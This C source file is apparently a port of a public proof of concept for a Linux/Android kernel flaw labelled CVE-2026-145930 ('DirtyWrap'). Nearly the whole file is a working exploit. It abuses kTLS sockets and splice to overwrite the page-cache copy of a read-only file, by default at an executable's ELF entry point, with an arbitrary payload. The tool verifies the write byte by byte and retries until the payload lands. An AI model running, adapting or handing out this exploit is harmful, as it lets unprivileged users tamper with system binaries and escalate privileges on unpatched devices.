// SPDX-License-Identifier: GPL-2.0-only
// dw.c — DirtyWrap (CVE-2026-145930) C port for Android/arm64.
// Deterministic route only (kernels >= 6.5 with MSG_SPLICE_PAGES), derived from
// the public PoC by Juan Agustin Niccolini (MIT). The write lands in the target's
// page-cache pages and never sets the dirty bit, so nothing reaches disk; a
// reboot (or writing the original bytes back the same way) restores the file.
//
// usage: dw <target-file> <payload-file> [--offset N] [--max N] [--dry]
//   --offset N   file offset to overwrite (default: e_entry from the ELF header)
//   --max N      use at most the first N bytes of the payload (max 4096)
//   --dry        check prerequisites only (socket, TCP_ULP "tls", TLS_TX); no splice/send
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <unistd.h>
#include <elf.h>

#ifndef SOL_TLS
#define SOL_TLS 282
#endif
#ifndef TCP_ULP
#define TCP_ULP 31
#endif
#define TLS_TX 1
#ifndef MSG_MORE
#define MSG_MORE 0x8000
#endif
#ifndef SPLICE_F_MORE
#define SPLICE_F_MORE 4
#endif

#define MAX_PAYLOAD 4096
#define MAX_STALL 8

static unsigned char *pl;
static size_t pl_len;
static int tfd;
static long off;

static void fail(const char *what)
{
    fprintf(stderr, "[-] %s: %s\n", what, strerror(errno));
    exit(1);
}

static void usage(void)
{
    fprintf(stderr, "usage: dw <target-file> <payload-file> [--offset N] [--max N] [--dry]\n");
    exit(2);
}

/* Index of the first payload byte not yet present in the page cache, or -1. */
static long first_wrong(void)
{
    unsigned char cur[MAX_PAYLOAD];
    if (pread(tfd, cur, pl_len, off) != (ssize_t)pl_len)
        fail("pread target");
    for (size_t i = 0; i < pl_len; i++)
        if (cur[i] != pl[i])
            return (long)i;
    return -1;
}

static int step(const char *what, long got, long want)
{
    if (got != want) {
        fprintf(stderr, "[-] %s = %ld (want %ld): %s\n", what, got, want,
                got < 0 ? strerror(errno) : "short");
        return -1;
    }
    return 0;
}

int main(int argc, char **argv)
{
    if (argc < 3)
        usage();
    const char *tp = argv[1], *pp = argv[2];
    long offarg = -1, maxn = 0;
    int dry = 0;

    for (int i = 3; i < argc; i++) {
        if (!strcmp(argv[i], "--offset") && i + 1 < argc)
            offarg = strtol(argv[++i], NULL, 0);
        else if (!strcmp(argv[i], "--max") && i + 1 < argc)
            maxn = strtol(argv[++i], NULL, 0);
        else if (!strcmp(argv[i], "--dry"))
            dry = 1;
        else
            usage();
    }

    tfd = open(tp, O_RDONLY);
    if (tfd < 0)
        fail("open target");
    off = offarg;
    if (off < 0) {
        /* e_entry sits at offset 24 of the ELF64 header. Translate the entry
           vaddr to a file offset through the program headers (for PIE binaries
           with a vaddr-0 base this equals the vaddr itself). */
        unsigned char eh[64], ph[56];
        if (pread(tfd, eh, sizeof eh, 0) != sizeof eh || memcmp(eh, ELFMAG, SELFMAG))
            fail("not an ELF (pass --offset)");
        uint64_t entry;
        memcpy(&entry, eh + 24, 8);
        uint64_t phoff;
        memcpy(&phoff, eh + 32, 8);
        uint16_t phentsize, phnum;
        memcpy(&phentsize, eh + 54, 2);
        memcpy(&phnum, eh + 56, 2);
        if (phentsize != sizeof ph)
            fail("unexpected e_phentsize (pass --offset)");
        off = -1;
        for (uint16_t i = 0; i < phnum; i++) {
            if (pread(tfd, ph, sizeof ph, (off_t)(phoff + i * phentsize)) != sizeof ph)
                fail("pread phdr");
            uint32_t p_type;
            uint64_t p_offset, p_vaddr, p_filesz;
            memcpy(&p_type, ph, 4);
            memcpy(&p_offset, ph + 8, 8);
            memcpy(&p_vaddr, ph + 16, 8);
            memcpy(&p_filesz, ph + 32, 8);
            if (p_type == PT_LOAD && entry >= p_vaddr && entry < p_vaddr + p_filesz) {
                off = (long)(entry - p_vaddr + p_offset);
                break;
            }
        }
        if (off < 0)
            fail("entry not inside any PT_LOAD (pass --offset)");
    }
    if (off <= 0 || off > (1L << 30))
        fail("bad offset");

    int pfd = open(pp, O_RDONLY);
    if (pfd < 0)
        fail("open payload");
    pl = malloc(MAX_PAYLOAD);
    if (!pl)
        fail("malloc");
    ssize_t n = read(pfd, pl, MAX_PAYLOAD);
    if (n <= 0)
        fail("read payload");
    pl_len = (size_t)n;
    if (maxn > 0 && pl_len > (size_t)maxn)
        pl_len = (size_t)maxn;
    printf("[*] target=%s offset=%#lx payload=%zu bytes\n", tp, off, pl_len);

    long pos = first_wrong();
    if (pos < 0) {
        printf("[=] page cache already matches payload; nothing to do\n");
        return 0;
    }
    printf("[*] first differing byte at +%ld\n", pos);

    /* kTLS socket: loopback self-connect, then attach the TLS ULP. */
    int s = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
    if (s < 0)
        fail("socket");
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof sa);
    sa.sin_family = AF_INET;
    sa.sin_port = 0;
    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(s, (struct sockaddr *)&sa, sizeof sa) < 0)
        fail("bind");
    socklen_t sl = sizeof sa;
    if (getsockname(s, (struct sockaddr *)&sa, &sl) < 0)
        fail("getsockname");
    if (connect(s, (struct sockaddr *)&sa, sizeof sa) < 0)
        fail("self-connect");
    if (setsockopt(s, IPPROTO_TCP, TCP_ULP, "tls", 3) < 0)
        fail("setsockopt(TCP_ULP, \"tls\")");
    /* AES-GCM-128 crypto_info with an all-zero key: version 0x0303, cipher 51,
       then 36 zero bytes (iv/key/salt/seq). The record is corrupted on purpose,
       never decrypted, so the key does not matter. */
    unsigned char ci[40] = {0x03, 0x03, 0x33};
    if (setsockopt(s, SOL_TLS, TLS_TX, ci, sizeof ci) < 0)
        fail("setsockopt(SOL_TLS, TLS_TX)");
    printf("[+] kTLS TX attached\n");
    if (dry) {
        printf("[=] dry run: prerequisites OK\n");
        return 0;
    }

    int p[2], sp[2];
    if (pipe(p) < 0)
        fail("pipe");
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sp) < 0)
        fail("socketpair");
    static char buf[1 << 16];
    static const char sixteen[16] = "CCCCCCCCCCCCCCCC";
    int pass = 0, stall = 0;

    while (pos >= 0) {
        /* At most one page's worth per pass, never straddling a page boundary. */
        size_t room = 4096 - (size_t)((off + pos) & 4095);
        size_t len = pl_len - (size_t)pos;
        if (len > room)
            len = room;

        if (lseek(tfd, off + pos, SEEK_SET) < 0)
            fail("lseek");

        /* Splice the target's page-cache pages into a TLS record held open with
           MSG_MORE, splice 16 adjacent socketpair bytes so the next clone
           coalesces instead of adding an entry, then a MSG_MORE send() whose
           payload lands on the stale copy cursor - i.e. on the file pages. */
        if (step("splice file->pipe", splice(tfd, NULL, p[1], NULL, len, 0), (long)len))
            return 1;
        if (step("splice pipe->sock (file)", splice(p[0], NULL, s, NULL, len, SPLICE_F_MORE), (long)len))
            return 1;
        if (step("send socketpair", send(sp[0], sixteen, 16, 0), 16))
            return 1;
        if (step("splice pair->pipe", splice(sp[1], NULL, p[1], NULL, 16, 0), 16))
            return 1;
        if (step("splice pipe->sock (pair)", splice(p[0], NULL, s, NULL, 16, SPLICE_F_MORE), 16))
            return 1;
        if (step("send payload", send(s, pl + pos, len, MSG_MORE), (long)len))
            return 1;
        /* Flush the record, then drain whatever is readable without blocking. */
        if (step("send flush", send(s, "Z", 1, 0), 1))
            return 1;
        for (;;) {
            ssize_t r = recv(s, buf, sizeof buf, MSG_DONTWAIT);
            if (r <= 0)
                break;
        }

        long nxt = first_wrong();
        printf("[*] pass %d: pos=%ld n=%zu -> %ld\n", ++pass, pos, len, nxt);
        if (nxt == pos) {
            if (++stall >= MAX_STALL) {
                fprintf(stderr, "[-] no progress after %d passes (kernel likely patched)\n", stall);
                return 2;
            }
        } else {
            stall = 0;
        }
        pos = nxt;
    }

    printf("[+] page cache overwritten in %d passes; disk untouched\n", pass);
    return 0;
}
